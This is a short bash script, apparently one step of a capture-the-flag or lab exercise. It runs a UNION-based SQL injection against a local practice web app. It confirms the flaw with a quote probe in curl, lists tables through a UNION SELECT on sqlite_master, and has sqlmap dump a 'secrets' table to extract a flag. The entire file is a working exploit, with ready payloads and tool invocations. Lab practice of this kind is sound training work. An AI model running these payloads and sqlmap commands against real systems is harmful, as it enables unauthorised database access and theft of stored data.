#!/usr/bin/env bash
# 08 UNION SQL injection from a Kali terminal: confirm by hand with curl, then let sqlmap dump the table.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/sqli/products
curl -s -G $U --data-urlencode "q='" | head -c 200; echo
curl -s -G $U --data-urlencode "q=zzz' UNION SELECT 1,name,sql FROM sqlite_master WHERE type='table'-- -" | jq -c '.results[]' | head -3
sqlmap -u "$U?q=x" -p q --batch --dbms=sqlite --dump -T secrets --flush-session --output-dir /tmp/wk/sqlmap --disable-coloring 2>&1 \
  | grep -E 'Type:|Payload:|FLAG' | tee /tmp/wk/w08
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w08 | head -1)"
